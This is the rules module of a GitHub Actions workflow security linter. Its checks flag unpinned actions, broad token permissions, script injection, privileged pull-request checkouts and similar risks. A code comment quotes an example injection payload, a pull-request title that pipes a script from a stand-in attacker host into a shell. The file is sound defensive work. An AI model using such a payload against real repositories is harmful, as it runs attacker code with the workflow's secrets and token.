import { isScalar, isSeq } from 'yaml';
import { text, type Finding, type Severity, type Workflow } from '../workflow.js';

export type Rule = {
  id: string;
  severity: Severity;
  title: string;
  /** Why it matters and how to fix it; shown in SARIF and `wfguard rules`. */
  help: string;
  check: (workflow: Workflow) => Finding[];
};

const FULL_SHA = /@[0-9a-f]{40}$/;
const PR_TARGET_TRIGGERS = ['pull_request_target', 'workflow_run'];
const PR_TRIGGERS = ['pull_request', 'pull_request_target'];

/**
 * Expressions an outside contributor controls. Interpolated into a shell script, any of them can run
 * commands with the workflow's token: a PR titled `"; curl evil.sh | sh #` is enough.
 */
export const UNTRUSTED_CONTEXT =
  /\bgithub\.(head_ref|event\.(issue\.(title|body)|pull_request\.(title|body|head\.(ref|label)|head\.repo\.(default_branch|description|homepage))|comment\.body|review\.body|review_comment\.body|discussion\.(title|body)|pages\.[^.\s]+\.page_name|commits\.[^.\s]+\.(message|author\.(email|name))|head_commit\.(message|author\.(email|name))|workflow_run\.(head_branch|head_commit\.(message|author\.(email|name))|display_title|pull_requests\.[^.\s]+\.head\.ref)|release\.(name|body)|inputs\.[\w-]+))/;

const EXPRESSION = /\$\{\{([\s\S]*?)\}\}/g;

function untrustedExpressions(script: string): string[] {
  return [...script.matchAll(EXPRESSION)]
    .map((match) => match[1]?.trim() ?? '')
    .filter((expression) => UNTRUSTED_CONTEXT.test(expression));
}

function uses(workflow: Workflow): Array<{ ref: string; node: unknown }> {
  return workflow.jobs.flatMap((job) => [
    ...(job.uses ? [{ ref: job.uses, node: job.node.get('uses', true) }] : []),
    ...job.steps.flatMap((step) => (step.uses ? [{ ref: step.uses, node: step.node.get('uses', true) }] : [])),
  ]);
}

const isCheckout = (ref: string | null) => ref !== null && /^actions\/checkout@/.test(ref);

export const RULES: Rule[] = [
  {
    id: 'unpinned-action',
    severity: 'error',
    title: 'Action or reusable workflow is not pinned to a commit SHA',
    help: 'Tags and branches can be moved to new code at any time, as in the tj-actions/changed-files compromise. Pin to a full 40-character commit SHA and keep the tag in a comment (`uses: actions/checkout@<sha> # v4.2.2`). `wfguard pin` does this for you.',
    check: (workflow) =>
      uses(workflow).flatMap(({ ref, node }) => {
        if (ref.startsWith('./')) return [];
        if (ref.startsWith('docker://')) {
          return ref.includes('@sha256:')
            ? []
            : [
                workflow.finding(
                  'unpinned-action',
                  'error',
                  `Docker image ${ref} is not pinned to a digest`,
                  workflow.locate(node),
                ),
              ];
        }
        return FULL_SHA.test(ref)
          ? []
          : [
              workflow.finding(
                'unpinned-action',
                'error',
                `${ref} is not pinned to a commit SHA`,
                workflow.locate(node),
              ),
            ];
      }),
  },
  {
    id: 'missing-permissions',
    severity: 'warning',
    title: 'GITHUB_TOKEN permissions are not declared',
    help: 'Without a `permissions` block the token gets the repository default, which is often read-write for everything. Declare `permissions: {}` or `contents: read` at the top and grant more per job.',
    check: (workflow) => {
      if (workflow.root.has('permissions')) return [];
      return workflow.jobs
        .filter((job) => !job.node.has('permissions'))
        .map((job) =>
          workflow.finding(
            'missing-permissions',
            'warning',
            `Job "${job.id}" runs with the default token permissions; declare them at the workflow or job level`,
            workflow.locate(job.key),
          ),
        );
    },
  },
  {
    id: 'excessive-permissions',
    severity: 'error',
    title: 'write-all permissions',
    help: '`write-all` hands every scope to every step, including third-party actions. Grant only the scopes a job needs, at job level.',
    check: (workflow) => {
      const scopes = [
        { node: workflow.root.get('permissions', true), where: 'The workflow' },
        ...workflow.jobs.map((job) => ({ node: job.node.get('permissions', true), where: `Job "${job.id}"` })),
      ];
      return scopes
        .filter(({ node }) => isScalar(node) && node.value === 'write-all')
        .map(({ node, where }) =>
          workflow.finding(
            'excessive-permissions',
            'error',
            `${where} grants write-all permissions`,
            workflow.locate(node),
          ),
        );
    },
  },
  {
    id: 'script-injection',
    severity: 'error',
    title: 'Untrusted input interpolated into a script',
    help: '`${{ }}` is replaced before the shell runs, so attacker-controlled text becomes code. Pass it through an environment variable instead: `env: { TITLE: ${{ github.event.pull_request.title }} }` and use `"$TITLE"`.',
    check: (workflow) =>
      workflow.jobs.flatMap((job) =>
        job.steps.flatMap((step) => {
          const scripts = [
            ...(step.run ? [{ script: step.run, node: step.node.get('run', true) }] : []),
            ...(step.uses?.startsWith('actions/github-script@') && step.with['script']
              ? [{ script: step.with['script'], node: step.node.getIn(['with', 'script'], true) }]
              : []),
          ];
          return scripts.flatMap(({ script, node }) =>
            untrustedExpressions(script).map((expression) =>
              workflow.finding(
                'script-injection',
                'error',
                `Job "${job.id}" interpolates \${{ ${expression} }} into a script; pass it through env instead`,
                workflow.locate(node),
              ),
            ),
          );
        }),
      ),
  },
  {
    id: 'dangerous-checkout',
    severity: 'error',
    title: 'Privileged trigger checks out pull request code',
    help: '`pull_request_target` and `workflow_run` run with secrets and a write token. Checking out the PR head and building it runs the attacker\'s code with those privileges ("pwn request"). Use `pull_request` for building untrusted code, or keep the privileged job away from the checked-out files.',
    check: (workflow) => {
      if (!PR_TARGET_TRIGGERS.some((trigger) => workflow.triggers.has(trigger))) return [];
      return workflow.jobs.flatMap((job) =>
        job.steps
          .filter((step) => isCheckout(step.uses))
          .filter(
            (step) =>
              /github\.(head_ref|event\.(pull_request\.head|workflow_run\.head)|event\.number)|refs\/pull\//.test(
                step.with['ref'] ?? '',
              ) || (step.with['repository'] ?? '').includes('pull_request.head'),
          )
          .map((step) =>
            workflow.finding(
              'dangerous-checkout',
              'error',
              `Job "${job.id}" checks out pull request code in a privileged workflow`,
              workflow.locate(step.node),
            ),
          ),
      );
    },
  },
  {
    id: 'secrets-inherit',
    severity: 'warning',
    title: 'All secrets passed to a reusable workflow',
    help: '`secrets: inherit` gives the called workflow every secret of the caller, including ones it never uses. Pass the secrets it needs by name.',
    check: (workflow) =>
      workflow.jobs
        .filter((job) => text(job.node.get('secrets', true)) === 'inherit')
        .map((job) =>
          workflow.finding(
            'secrets-inherit',
            'warning',
            `Job "${job.id}" passes all secrets to ${job.uses ?? 'a reusable workflow'}`,
            workflow.locateKey(job.node, 'secrets'),
          ),
        ),
  },
  {
    id: 'checkout-persist-credentials',
    severity: 'warning',
    title: 'Checkout leaves the token in .git/config',
    help: '`actions/checkout` stores the token in the repository config by default, where every later step (and anything uploaded as an artifact) can read it. Set `persist-credentials: false` unless a later step pushes.',
    check: (workflow) =>
      workflow.jobs.flatMap((job) =>
        job.steps
          .filter((step) => isCheckout(step.uses) && step.with['persist-credentials'] !== 'false')
          .map((step) =>
            workflow.finding(
              'checkout-persist-credentials',
              'warning',
              `Job "${job.id}" checks out without persist-credentials: false`,
              workflow.locate(step.node),
            ),
          ),
      ),
  },
  {
    id: 'self-hosted-on-pull-request',
    severity: 'warning',
    title: 'Self-hosted runner reachable from pull requests',
    help: 'Code from a fork can run on a self-hosted runner and persist there across jobs. Use GitHub-hosted or ephemeral runners for pull requests.',
    check: (workflow) => {
      if (!PR_TRIGGERS.some((trigger) => workflow.triggers.has(trigger))) return [];
      return workflow.jobs.flatMap((job) => {
        const runsOn = job.node.get('runs-on', true);
        const labels = isSeq(runsOn) ? runsOn.items.map(text) : [text(runsOn)];
        return labels.includes('self-hosted')
          ? [
              workflow.finding(
                'self-hosted-on-pull-request',
                'warning',
                `Job "${job.id}" runs pull request code on a self-hosted runner`,
                workflow.locate(runsOn),
              ),
            ]
          : [];
      });
    },
  },
  {
    id: 'missing-timeout',
    severity: 'note',
    title: 'Job has no timeout',
    help: 'A hung job runs for six hours by default and blocks runners and merges. Set `timeout-minutes` to a few times the normal duration.',
    check: (workflow) =>
      workflow.jobs
        .filter((job) => !job.uses && !job.node.has('timeout-minutes'))
        .map((job) =>
          workflow.finding(
            'missing-timeout',
            'note',
            `Job "${job.id}" has no timeout-minutes`,
            workflow.locate(job.key),
          ),
        ),
  },
];

export const RULE_IDS = RULES.map((rule) => rule.id);
